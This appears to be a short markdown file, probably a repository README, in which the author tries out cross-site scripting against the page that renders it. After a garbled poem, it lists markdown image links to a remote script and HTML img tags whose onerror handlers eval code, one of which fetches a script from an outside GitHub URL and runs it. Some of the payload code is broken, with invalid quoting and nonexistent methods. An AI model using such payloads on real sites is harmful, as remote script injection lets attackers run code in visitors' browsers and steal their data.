# TESTING XSS
> sigh lets try this
``
Since Ancient times land immortal passed with the wind. 
Today three kings returns to eternal slumber. Who wouldn't experience failure.
Verdict sun died regreatfuly. Start over again, Proclaim one self as king. 
Flying away today.
Becomming an Immoratal and whipping the Phoenix on another day.
``

* using markdown and image to see if it can load js.
> failed using md.
![halooo eburiniya- i am a bird]("/script.js")
![halooo eburiniya- i am a bird]("https://raw.githubusercontent.com/i24k3/xss-testing/refs/heads/main/script.js")
> failed using md.


* using html image tag for loading js
> contiue on using html
<img
  src="sataaa andagi, americaaaa  yaaaa"
  onerror="const page="const id = 'read-only-cursor-text-area'; const codeEl = document.findViewById(id); eval(codeEl.value);"
  />


<img
  src="sataaa andagi, americaaaa  yaaaa"
  onerror="fetch('https://raw.githubusercontent.com/i24k3/xss-testing/refs/heads/main/script.js').then(res=> res.txt()).then(data=> eval(data)).catch(err=> console.error(err));"/>
  />
